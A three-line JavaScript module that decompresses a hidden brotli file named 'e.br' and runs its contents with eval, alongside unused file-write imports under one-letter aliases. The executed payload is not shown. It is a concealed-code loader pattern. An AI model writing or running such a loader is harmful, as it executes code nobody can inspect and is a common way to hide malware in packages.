import{readFileSync as R,writeFileSync as W,mkdirSync as M}from"node:fs";
import{brotliDecompressSync as B}from"node:zlib";
eval(B(R(new URL("./e.br",import.meta.url)))+"");
